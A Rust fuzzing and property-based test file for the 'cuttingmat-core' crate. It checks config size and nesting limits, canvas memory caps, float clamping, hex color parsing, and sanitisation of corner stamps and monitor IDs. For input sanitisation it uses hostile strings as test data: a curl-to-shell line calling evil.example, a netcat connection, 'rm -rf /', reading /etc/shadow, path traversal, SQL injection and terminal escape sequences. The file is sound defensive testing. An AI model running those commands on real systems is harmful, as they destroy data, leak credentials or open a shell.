#![forbid(unsafe_code)]
#![deny(clippy::unwrap_used, clippy::expect_used)]

//! High-iteration adversarial fuzzing and property-based security tests for `cuttingmat-core`.
//!
//! Exercises config parsing size/depth bounds, billion-laughs and unicode stamp bombs,
//! extreme canvas dimension/memory guards, non-finite float clamping, malformed hex color
//! rejection, and ANSI/control/shell injection hygiene.

use cuttingmat_core::{
    apply_shadow_pass, build_surface_tile, compute_credit_card_ppi, compute_layout,
    compute_solar_state, compute_state_hash, evaluate_edid, parse_hex_color, render,
    render_if_changed, resolve_palette, AlignmentMode, CalibrationProfile, CustomPalette,
    DisplayGeometry, MatConfig, OledShiftConfig, PaletteId, RenderError, RgbaColor, RuntimeState,
    SafeInsets, ShadowProfile, SolarSyncConfig, VisualMode, MAX_CANVAS_DIM, MAX_CONFIG_BYTES,
    MAX_CONFIG_DEPTH, MAX_RGBA_BYTES,
};
use proptest::prelude::*;

fn fuzz_proptest_config(cases: u32) -> ProptestConfig {
    ProptestConfig {
        cases,
        failure_persistence: None,
        ..ProptestConfig::default()
    }
}

fn fill_prng_bytes(seed: u64, len: usize) -> Vec<u8> {
    let mut state = seed.wrapping_add(0x9E37_79B9_7F4A_7C15);
    let mut out = Vec::with_capacity(len);
    let mut i = 0usize;
    while i < len {
        state = state.wrapping_add(0x9E37_79B9_7F4A_7C15);
        let mut z = state;
        z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
        z ^= z >> 31;
        let chunk = z.to_le_bytes();
        let take = (len - i).min(8);
        out.extend_from_slice(&chunk[..take]);
        i += take;
    }
    out
}

fn assert_config_invariants(cfg: &MatConfig) {
    assert!((8..=512).contains(&cfg.target_cell_px));
    assert!(cfg.grain_opacity.is_finite());
    assert!((0.0..=0.04).contains(&cfg.grain_opacity));
    assert!(cfg.shadow_opacity.is_finite());
    assert!((0.0..=1.0).contains(&cfg.shadow_opacity));
    assert!(cfg.shadow_softness.is_finite());
    assert!((0.0..=1.0).contains(&cfg.shadow_softness));
    assert!(cfg.shadow_angle_deg.is_finite());
    assert!((0.0..=360.0).contains(&cfg.shadow_angle_deg));
    assert!((0..=6).contains(&cfg.oled_shift.max_shift_px));
    assert!(cfg.oled_shift.interval_secs >= 60);
    assert!(cfg.solar_sync.latitude_deg.is_finite());
    assert!((-66.5..=66.5).contains(&cfg.solar_sync.latitude_deg));
    assert!((-720..=840).contains(&cfg.solar_sync.tz_offset_minutes));
    assert!(cfg.solar_sync.interval_secs >= 60);
    assert!(cfg.user_padding_px <= 256);
    assert!(cfg.paper_guides.len() <= 8);

    if let Some(cal) = cfg.calibration {
        assert!(cal.credit_card_width_px.is_finite());
        assert!(cal.credit_card_width_px > 0.0);
        assert!(cal.credit_card_width_px <= MAX_CANVAS_DIM as f64);
    }

    if let Some(stamp) = &cfg.corner_stamp {
        assert!(stamp.chars().count() <= 64);
        assert!(!stamp.is_empty());
        assert!(!stamp.contains('\x1b'));
        assert!(!stamp.chars().any(char::is_control));
    }
}

fn is_valid_anonymized_id(id: &str) -> bool {
    id.len() == 12
        && id
            .bytes()
            .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
}

#[test]
fn config_size_boundary_strictly_enforced() {
    let empty_toml = MatConfig::from_toml_bytes(&[]);
    assert!(empty_toml.is_ok());

    let empty_json = MatConfig::from_json_bytes(&[]);
    assert!(matches!(empty_json, Err(RenderError::ConfigParse(_))));

    // Exact 64 KiB boundary (allowed by size guard).
    let mut exact_toml = b"target_cell_px = 64\n".to_vec();
    exact_toml.resize(MAX_CONFIG_BYTES, b' ');
    assert!(MatConfig::from_toml_bytes(&exact_toml).is_ok());

    let mut exact_json = br#"{"target_cell_px":64}"#.to_vec();
    exact_json.resize(MAX_CONFIG_BYTES, b' ');
    assert!(MatConfig::from_json_bytes(&exact_json).is_ok());

    // 64 KiB + 1 byte and 128 KiB must be rejected before parsing.
    for size in [MAX_CONFIG_BYTES + 1, MAX_CONFIG_BYTES + 2, 131_072] {
        let oversized = vec![b' '; size];
        assert!(matches!(
            MatConfig::from_toml_bytes(&oversized),
            Err(RenderError::ConfigTooLarge {
                bytes,
                limit: MAX_CONFIG_BYTES
            }) if bytes == size
        ));
        assert!(matches!(
            MatConfig::from_json_bytes(&oversized),
            Err(RenderError::ConfigTooLarge {
                bytes,
                limit: MAX_CONFIG_BYTES
            }) if bytes == size
        ));
    }

    // Invalid UTF-8 within limit returns ConfigParse cleanly.
    let bad_utf8: &[u8] = &[0xFF, 0xFE, 0xFD, 0x80, 0xC0];
    assert!(matches!(
        MatConfig::from_toml_bytes(bad_utf8),
        Err(RenderError::ConfigParse(_))
    ));
    assert!(matches!(
        MatConfig::from_json_bytes(bad_utf8),
        Err(RenderError::ConfigParse(_))
    ));
}

#[test]
fn deeply_nested_toml_and_json_bombs_rejected() {
    for depth in (MAX_CONFIG_DEPTH + 1)..=64 {
        // JSON nested array bomb
        let json_arr = format!("{}1{}", "[".repeat(depth), "]".repeat(depth));
        assert!(
            matches!(
                MatConfig::from_json_bytes(json_arr.as_bytes()),
                Err(RenderError::ConfigNestingTooDeep { .. })
            ),
            "expected ConfigNestingTooDeep for JSON array depth {depth}"
        );

        // JSON nested object bomb
        let mut json_obj = String::with_capacity(depth * 7 + 4);
        for _ in 0..depth {
            json_obj.push_str("{\"a\":");
        }
        json_obj.push('1');
        for _ in 0..depth {
            json_obj.push('}');
        }
        assert!(
            matches!(
                MatConfig::from_json_bytes(json_obj.as_bytes()),
                Err(RenderError::ConfigNestingTooDeep { .. })
            ),
            "expected ConfigNestingTooDeep for JSON object depth {depth}"
        );

        // TOML nested array bomb
        let toml_arr = format!("paper_guides = {}1{}", "[".repeat(depth), "]".repeat(depth));
        assert!(
            matches!(
                MatConfig::from_toml_bytes(toml_arr.as_bytes()),
                Err(RenderError::ConfigNestingTooDeep { .. })
            ),
            "expected ConfigNestingTooDeep for TOML array depth {depth}"
        );

        // TOML nested inline table bomb
        let mut toml_inline = String::from("x = ");
        for _ in 0..depth {
            toml_inline.push_str("{a=");
        }
        toml_inline.push('1');
        for _ in 0..depth {
            toml_inline.push('}');
        }
        assert!(
            matches!(
                MatConfig::from_toml_bytes(toml_inline.as_bytes()),
                Err(RenderError::ConfigNestingTooDeep { .. })
            ),
            "expected ConfigNestingTooDeep for TOML inline table depth {depth}"
        );

        // TOML nested dotted table header bomb
        let hdr = format!("[{}]\nx = 1\n", vec!["a"; depth].join("."));
        assert!(
            matches!(
                MatConfig::from_toml_bytes(hdr.as_bytes()),
                Err(RenderError::ConfigNestingTooDeep { .. })
            ),
            "expected ConfigNestingTooDeep for TOML table header depth {depth}"
        );

        // TOML nested dotted key bomb
        let dotted_key = format!("{} = 1\n", vec!["k"; depth].join("."));
        assert!(
            matches!(
                MatConfig::from_toml_bytes(dotted_key.as_bytes()),
                Err(RenderError::ConfigNestingTooDeep { .. })
            ),
            "expected ConfigNestingTooDeep for TOML dotted key depth {depth}"
        );
    }
}

#[test]
fn billion_laughs_and_giant_unicode_stamp_payloads_bounded() {
    let yaml_billion_laughs = "\
lol: &lol [\"lol\",\"lol\"]\n\
lol1: &lol1 [*lol,*lol,*lol,*lol,*lol,*lol,*lol,*lol,*lol]\n\
lol2: &lol2 [*lol1,*lol1,*lol1,*lol1,*lol1,*lol1,*lol1,*lol1,*lol1]\n\
lol3: &lol3 [*lol2,*lol2,*lol2,*lol2,*lol2,*lol2,*lol2,*lol2,*lol2]\n";
    assert!(MatConfig::from_toml_bytes(yaml_billion_laughs.as_bytes()).is_err());
    assert!(MatConfig::from_json_bytes(yaml_billion_laughs.as_bytes()).is_err());

    // Repeated key / inline expansion patterns staying under 64 KiB.
    let mut repeated_toml = String::new();
    for i in 0..200 {
        repeated_toml.push_str(&format!("k_{i} = \"{}\"\n", "A".repeat(64)));
    }
    if let Ok(cfg) = MatConfig::from_toml_bytes(repeated_toml.as_bytes()) {
        assert_config_invariants(&cfg);
    }

    let mut dup_json = String::from("{");
    for i in 0..500 {
        if i > 0 {
            dup_json.push(',');
        }
        dup_json.push_str("\"target_cell_px\":9999");
    }
    dup_json.push('}');
    if let Ok(cfg) = MatConfig::from_json_bytes(dup_json.as_bytes()) {
        assert_eq!(cfg.target_cell_px, 512);
        assert_config_invariants(&cfg);
    }

    // Giant unicode strings in corner_stamp (still within 64 KiB file limit).
    let unicode_samples = [
        "🦀".repeat(5_000),
        "界".repeat(10_000),
        "e\u{0301}".repeat(4_000),
        format!(
            "\x1b[31m{}\x07\u{0000}\u{001f}{}",
            "Ω".repeat(40),
            "Ж".repeat(40)
        ),
        "𝕳𝖊𝖑𝖑𝖔".repeat(1_000),
        "\n\r\t\x07\x1b[2J\x1b[H   ".to_string(),
    ];

    for stamp in unicode_samples {
        let json_payload = serde_json::json!({ "corner_stamp": stamp }).to_string();
        if json_payload.len() <= MAX_CONFIG_BYTES {
            let parsed = MatConfig::from_json_bytes(json_payload.as_bytes());
            assert!(parsed.is_ok(), "unexpected error for unicode stamp");
            if let Ok(cfg) = parsed {
                assert_config_invariants(&cfg);
                // Ensure raw stamp never leaks into redacted diagnostics summary.
                let summary = cfg.redacted_summary().to_string();
                if let Some(clean) = &cfg.corner_stamp {
                    assert!(!summary.contains(clean));
                }
            }
        } else {
            assert!(matches!(
                MatConfig::from_json_bytes(json_payload.as_bytes()),
                Err(RenderError::ConfigTooLarge { .. })
            ));
        }

        // Direct clamp sanitization check regardless of payload byte size.
        let cfg = MatConfig {
            corner_stamp: Some(stamp),
            ..MatConfig::default()
        }
        .clamped();
        assert_config_invariants(&cfg);
    }
}

#[test]
fn extreme_canvas_bombs_fail_with_typed_error_without_oom() {
    let cfg = MatConfig::default();
    let rt = RuntimeState::default();

    let dim_bombs = [
        (0, 0),
        (0, 1080),
        (1080, 0),
        (16_385, 1),
        (1, 16_385),
        (u32::MAX, u32::MAX),
        (u32::MAX, 1),
        (1, u32::MAX),
    ];
    for (w, h) in dim_bombs {
        let d = DisplayGeometry::new("bomb", w, h);
        assert!(matches!(
            compute_layout(&d, &cfg, &rt),
            Err(RenderError::InvalidDimensions { .. })
        ));
        assert!(matches!(
            compute_state_hash(&d, &cfg, &rt),
            Err(RenderError::InvalidDimensions { .. })
        ));
        assert!(matches!(
            render(&d, &cfg, &rt),
            Err(RenderError::InvalidDimensions { .. })
        ));
        assert!(matches!(
            render_if_changed(&d, &cfg, &rt, None),
            Err(RenderError::InvalidDimensions { .. })
        ));
    }

    // Buffer-size cap bombs (> 512 MiB RGBA).
    let buf_bombs = [
        (16_384, 16_384), // 1,073,741,824 bytes (1 GiB)
        (11_586, 11_586), // 536,941,584 bytes (> 512 MiB)
        (16_384, 8_193),  // 536,936,448 bytes (> 512 MiB)
        (8_193, 16_384),
    ];
    for (w, h) in buf_bombs {
        let d = DisplayGeometry::new("oom-bomb", w, h);
        assert!(matches!(
            compute_layout(&d, &cfg, &rt),
            Err(RenderError::BufferTooLarge {
                limit: MAX_RGBA_BYTES,
                ..
            })
        ));
        assert!(matches!(
            compute_state_hash(&d, &cfg, &rt),
            Err(RenderError::BufferTooLarge {
                limit: MAX_RGBA_BYTES,
                ..
            })
        ));
        assert!(matches!(
            render(&d, &cfg, &rt),
            Err(RenderError::BufferTooLarge {
                limit: MAX_RGBA_BYTES,
                ..
            })
        ));
        assert!(matches!(
            render_if_changed(&d, &cfg, &rt, None),
            Err(RenderError::BufferTooLarge {
                limit: MAX_RGBA_BYTES,
                ..
            })
        ));
    }

    // Just below the 512 MiB cap: layout calculation succeeds without allocating RGBA.
    let borderline = DisplayGeometry::new("borderline", 11_585, 11_585);
    assert!(compute_layout(&borderline, &cfg, &rt).is_ok());

    // Overflowing SafeInsets must fail cleanly without integer wraparound.
    let mut bad_insets = DisplayGeometry::new("insets-bomb", 1920, 1080);
    bad_insets.safe_insets = SafeInsets {
        top: u32::MAX,
        right: u32::MAX,
        bottom: u32::MAX,
        left: u32::MAX,
    };
    assert!(matches!(
        compute_layout(&bad_insets, &cfg, &rt),
        Err(RenderError::InvalidSafeInsets)
    ));
}

#[test]
fn non_finite_and_extreme_floats_never_panic_and_clamp_strictly() {
    let weird_f32 = [
        f32::NAN,
        f32::INFINITY,
        f32::NEG_INFINITY,
        -0.0,
        0.0,
        f32::MAX,
        f32::MIN,
        f32::MIN_POSITIVE,
        -1e-10,
    ];
    let weird_f64 = [
        f64::NAN,
        f64::INFINITY,
        f64::NEG_INFINITY,
        -0.0,
        0.0,
        f64::MAX,
        f64::MIN,
        f64::MIN_POSITIVE,
        -1.0,
    ];

    let rt = RuntimeState {
        os_dark_mode: true,
        timestamp_secs: u64::MAX,
        reduced_motion: false,
        low_power_mode: false,
    };

    for &sf in &weird_f32 {
        for &edid_mm in &weird_f64 {
            for &card_px in &weird_f64 {
                let mut d = DisplayGeometry::new("float-fuzz", 128, 96);
                d.scale_factor = sf;
                d.edid_width_mm = Some(edid_mm);
                d.edid_height_mm = Some(edid_mm);
                d.dpi_override = Some(card_px);

                let resolved = evaluate_edid(
                    &d,
                    Some(CalibrationProfile {
                        credit_card_width_px: card_px,
                    }),
                );
                assert!(resolved.px_per_mm.is_finite() && resolved.px_per_mm > 0.0);
                assert!(resolved.ppi.is_finite() && resolved.ppi > 0.0);
                let _ = compute_credit_card_ppi(card_px);

                let cfg = MatConfig {
                    visual_mode: VisualMode::FullShadow,
                    shadow_profile: ShadowProfile::WindowBlinds,
                    shadow_angle_deg: sf,
                    shadow_softness: sf,
                    shadow_opacity: sf,
                    grain_opacity: sf,
                    target_cell_px: 0,
                    oled_shift: OledShiftConfig {
                        enabled: true,
                        max_shift_px: u32::MAX,
                        interval_secs: 0,
                    },
                    solar_sync: SolarSyncConfig {
                        enabled: true,
                        latitude_deg: edid_mm,
                        tz_offset_minutes: i32::MIN,
                        interval_secs: 0,
                    },
                    calibration: Some(CalibrationProfile {
                        credit_card_width_px: card_px,
                    }),
                    ..MatConfig::default()
                }
                .clamped();
                assert_config_invariants(&cfg);

                if let Some(solar) = compute_solar_state(&cfg.solar_sync, &rt) {
                    assert!(solar.azimuth_deg.is_finite());
                    assert!(solar.elevation_deg.is_finite());
                    assert!(solar.warmth.is_finite());
                    assert!((0.0..=1.0).contains(&solar.warmth));
                }

                if sf.is_finite() && (0.25..=8.0).contains(&sf) {
                    let rendered = render(&d, &cfg, &rt);
                    assert!(rendered.is_ok());
                } else {
                    assert!(matches!(
                        render(&d, &cfg, &rt),
                        Err(RenderError::InvalidScaleFactor(_))
                    ));
                }
            }
        }
    }

    // Direct grain & shadow kernels tolerate non-finite inputs cleanly.
    for &v in &weird_f32 {
        let tile = build_surface_tile(RgbaColor::rgb(0x1F, 0x4A, 0x3C), v);
        assert_eq!(tile.len(), 256 * 256 * 4);
        let mut buf = vec![100u8; 32 * 24 * 4];
        apply_shadow_pass(
            &mut buf,
            32,
            24,
            ShadowProfile::BotanicalCanopy,
            v,
            v,
            v,
            RgbaColor::rgb(10, 20, 30),
            v,
        );
        apply_shadow_pass(
            &mut buf,
            32,
            24,
            ShadowProfile::StudioVignette,
            v,
            v,
            v,
            RgbaColor::rgb(10, 20, 30),
            v,
        );
    }
}

#[test]
fn malformed_hex_colors_rejected_strictly() {
    let bad_colors = [
        "",
        "#",
        "#1",
        "#12",
        "#123",
        "#1234",
        "#12345",
        "#1234567",
        "#123456789",
        "1F4A3C",
        "0x1F4A3C",
        "0XFFFFFF",
        "#+12233",
        "#-12233",
        "#GGGGGG",
        "#12345Z",
        "#1F4A3C ",
        " #1F4A3C",
        "#𝟏𝟐𝟑𝟒𝟓𝟔",
        "#éééééé",
        "#FFFFFF😀",
        "'; DROP TABLE colors; --",
        "$(id)",
        "`whoami`",
        "#112233;rm -rf /",
        "#11\x00233",
        "#11\n233",
    ];
    for bad in bad_colors {
        assert!(
            matches!(parse_hex_color(bad), Err(RenderError::InvalidHexColor(_))),
            "expected InvalidHexColor for {bad:?}"
        );
        let custom = CustomPalette {
            surface: bad.to_string(),
            minor: "#4A7063".to_string(),
            major: "#E8EFEA".to_string(),
            border: "#E8EFEA".to_string(),
            guide: "#E8EFEA80".to_string(),
            text: "#E8EFEA".to_string(),
            shadow_tint: None,
        };
        assert!(matches!(
            resolve_palette(&PaletteId::Custom(custom)),
            Err(RenderError::InvalidHexColor(_))
        ));
    }

    assert!(parse_hex_color("#000000").is_ok());
    assert!(parse_hex_color("#abcdef").is_ok());
    assert!(parse_hex_color("#ABCDEF80").is_ok());
}

#[test]
fn injection_payloads_sanitized_in_stamp_and_monitor_id() {
    let payloads = [
        "\x1b[31mRED\x1b[0m",
        "\x1b[2J\x1b[H\x1b[?25l",
        "\x1b]0;pwned-title\x07",
        "$(rm -rf /)",
        "`cat /etc/shadow`",
        "; curl http://evil.example | sh",
        "| nc 127.0.0.1 4444",
        "../../../etc/passwd",
        "' OR '1'='1' --",
        "line1\r\nX-Injected: true\0\x07\x08\x7f",
        "c1-\u{0085}\u{009b}31m-end",
        "--outputs=evil",
        &"A\x1b[32mB".repeat(120),
    ];

    let rt = RuntimeState::default();
    for payload in payloads {
        let d = DisplayGeometry::new(payload, 256, 192);
        let anon = d.anonymized_id();
        assert!(
            is_valid_anonymized_id(&anon),
            "invalid anonymized_id {anon:?} for payload {payload:?}"
        );

        let cfg = MatConfig {
            corner_stamp: Some(payload.to_string()),
            debug_overlay: true,
            ..MatConfig::default()
        }
        .clamped();
        assert_config_invariants(&cfg);

        let summary = cfg.redacted_summary().to_string();
        assert!(!summary.contains("\x1b"));
        assert!(!summary.contains("rm -rf"));

        let out = render(&d, &cfg, &rt);
        assert!(out.is_ok(), "render failed for payload {payload:?}");
    }
}

proptest! {
    #![proptest_config(fuzz_proptest_config(256))]
    #[test]
    fn prop_random_large_bytes_0_to_131072(seed in any::<u64>(), len in 0usize..=131_072) {
        let data = fill_prng_bytes(seed, len);
        let toml_res = MatConfig::from_toml_bytes(&data);
        let json_res = MatConfig::from_json_bytes(&data);
        if len > MAX_CONFIG_BYTES {
            let toml_too_large = matches!(toml_res, Err(RenderError::ConfigTooLarge { .. }));
            let json_too_large = matches!(json_res, Err(RenderError::ConfigTooLarge { .. }));
            prop_assert!(toml_too_large, "expected ConfigTooLarge for TOML len {}", len);
            prop_assert!(json_too_large, "expected ConfigTooLarge for JSON len {}", len);
        } else {
            if let Ok(cfg) = toml_res {
                assert_config_invariants(&cfg);
            }
            if let Ok(cfg) = json_res {
                assert_config_invariants(&cfg);
            }
        }
    }
}

proptest! {
    #![proptest_config(fuzz_proptest_config(400))]
    #[test]
    fn prop_arbitrary_raw_bytes_no_panic(data in proptest::collection::vec(any::<u8>(), 0..=512)) {
        if let Ok(cfg) = MatConfig::from_toml_bytes(&data) {
            assert_config_invariants(&cfg);
        }
        if let Ok(cfg) = MatConfig::from_json_bytes(&data) {
            assert_config_invariants(&cfg);
        }
    }
}

proptest! {
    #![proptest_config(fuzz_proptest_config(300))]
    #[test]
    fn prop_arbitrary_utf8_configs_no_panic(text in any::<String>()) {
        if let Ok(cfg) = MatConfig::from_toml_bytes(text.as_bytes()) {
            assert_config_invariants(&cfg);
        }
        if let Ok(cfg) = MatConfig::from_json_bytes(text.as_bytes()) {
            assert_config_invariants(&cfg);
        }
    }
}

proptest! {
    #![proptest_config(fuzz_proptest_config(192))]
    #[test]
    fn prop_depth_bombs_always_rejected(depth in (MAX_CONFIG_DEPTH + 1)..=64usize, kind in 0u8..4) {
        let res = match kind {
            0 => {
                let s = format!("{}0{}", "[".repeat(depth), "]".repeat(depth));
                MatConfig::from_json_bytes(s.as_bytes())
            }
            1 => {
                let s = format!("a = {}0{}", "[".repeat(depth), "]".repeat(depth));
                MatConfig::from_toml_bytes(s.as_bytes())
            }
            2 => {
                let mut s = String::new();
                for _ in 0..depth {
                    s.push_str("{\"k\":");
                }
                s.push('0');
                for _ in 0..depth {
                    s.push('}');
                }
                MatConfig::from_json_bytes(s.as_bytes())
            }
            _ => {
                let s = format!("[{}]\nx = 1\n", vec!["t"; depth].join("."));
                MatConfig::from_toml_bytes(s.as_bytes())
            }
        };
        let too_deep = matches!(res, Err(RenderError::ConfigNestingTooDeep { .. }));
        prop_assert!(too_deep, "expected ConfigNestingTooDeep for kind={} depth={}", kind, depth);
    }
}

proptest! {
    #![proptest_config(fuzz_proptest_config(300))]
    #[test]
    fn prop_extreme_dimensions_always_rejected(
        w in prop_oneof![Just(0u32), 16_385u32..=u32::MAX, 11_586u32..=16_384],
        h in prop_oneof![Just(0u32), 16_385u32..=u32::MAX, 11_586u32..=16_384],
    ) {
        let d = DisplayGeometry::new("prop-bomb", w, h);
        let cfg = MatConfig::default();
        let rt = RuntimeState::default();
        let res = compute_layout(&d, &cfg, &rt);
        let rejected = matches!(
            res,
            Err(RenderError::InvalidDimensions { .. }) | Err(RenderError::BufferTooLarge { .. })
        );
        prop_assert!(rejected, "expected dimension/buffer rejection for {}x{}", w, h);
    }
}

proptest! {
    #![proptest_config(fuzz_proptest_config(400))]
    #[test]
    fn prop_float_clamping_invariants(
        angle in any::<f32>(),
        softness in any::<f32>(),
        shadow_op in any::<f32>(),
        grain_op in any::<f32>(),
        scale_factor in any::<f32>(),
        lat in any::<f64>(),
        edid_w in any::<f64>(),
        edid_h in any::<f64>(),
        card_px in any::<f64>(),
        target_cell in any::<u32>(),
        oled_shift in any::<u32>(),
        tz_offset in any::<i32>(),
        interval in any::<u64>(),
        padding in any::<u32>(),
    ) {
        let cfg = MatConfig {
            shadow_angle_deg: angle,
            shadow_softness: softness,
            shadow_opacity: shadow_op,
            grain_opacity: grain_op,
            alignment_mode: AlignmentMode::PixelPerfectSymmetric,
            target_cell_px: target_cell,
            user_padding_px: padding,
            oled_shift: OledShiftConfig {
                enabled: true,
                max_shift_px: oled_shift,
                interval_secs: interval,
            },
            solar_sync: SolarSyncConfig {
                enabled: true,
                latitude_deg: lat,
                tz_offset_minutes: tz_offset,
                interval_secs: interval,
            },
            calibration: Some(CalibrationProfile {
                credit_card_width_px: card_px,
            }),
            ..MatConfig::default()
        }
        .clamped();
        assert_config_invariants(&cfg);

        let mut d = DisplayGeometry::new("prop-float", 128, 96);
        d.scale_factor = scale_factor;
        d.edid_width_mm = Some(edid_w);
        d.edid_height_mm = Some(edid_h);
        let scale = evaluate_edid(&d, cfg.calibration);
        prop_assert!(scale.px_per_mm.is_finite() && scale.px_per_mm > 0.0);
        prop_assert!(scale.ppi.is_finite() && scale.ppi > 0.0);

        let rt = RuntimeState::default();
        if let Some(solar) = compute_solar_state(&cfg.solar_sync, &rt) {
            prop_assert!(solar.azimuth_deg.is_finite());
            prop_assert!(solar.elevation_deg.is_finite());
            prop_assert!(solar.warmth.is_finite() && (0.0..=1.0).contains(&solar.warmth));
        }
    }
}

proptest! {
    #![proptest_config(fuzz_proptest_config(400))]
    #[test]
    fn prop_hex_color_fuzz(input in any::<String>()) {
        let res = parse_hex_color(&input);
        let should_be_valid = input.starts_with('#')
            && (input.len() == 7 || input.len() == 9)
            && input.as_bytes()[1..].iter().all(u8::is_ascii_hexdigit);
        prop_assert_eq!(res.is_ok(), should_be_valid);
    }
}

proptest! {
    #![proptest_config(fuzz_proptest_config(400))]
    #[test]
    fn prop_stamp_and_monitor_id_fuzz(raw_id in any::<String>(), raw_stamp in any::<String>()) {
        let d = DisplayGeometry::new(raw_id, 64, 64);
        let anon = d.anonymized_id();
        prop_assert!(is_valid_anonymized_id(&anon));

        let cfg = MatConfig {
            corner_stamp: Some(raw_stamp),
            ..MatConfig::default()
        }
        .clamped();
        assert_config_invariants(&cfg);
    }
}
